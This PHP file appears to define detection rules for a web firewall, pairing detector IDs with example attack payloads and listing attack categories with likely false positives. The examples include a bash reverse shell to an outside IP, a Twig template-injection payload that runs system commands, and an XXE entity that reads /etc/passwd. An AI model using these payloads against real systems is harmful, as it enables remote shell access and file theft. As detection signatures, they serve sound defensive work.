<?php

// Below-threshold rule table: five detector IDs but only four category rows.
// The example payloads still match attack traits and are not exempt.
$rules = [
    'CMD-004' => ['A command that connects the server back.', 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', 'Interactive terminal.'],
    'SSTI-006' => ['A Twig filter that calls a system function.', "{{['id']|filter('system')}}", 'Commands through Twig.'],
    'XXE-001' => ['An entity whose content comes from a file.', '<!ENTITY x SYSTEM "file:///etc/passwd">', 'Reading server files.'],
    'XXE-007' => ['Declarations inside the document type.', '<!DOCTYPE a [<!ELEMENT a ANY>]>', 'Preparing an entity attack.'],
    'PHP-005' => ['A function used to decode hidden code.', 'base64_decode("ZXZhbA==")', 'Hiding malicious code.'],
];

$categories = [
    'sqli' => ['The attacker slips SQL into a value.', 'Technical content that quotes SQL.'],
    'xss' => ['The attacker submits HTML or JavaScript.', 'Rich-text editors.'],
    'ssti' => ['The attacker sends template syntax.', 'Document templates with placeholders.'],
    'xxe' => ['The attacker sends an XML document whose declarations.', 'XML imports that declare a DTD.'],
];
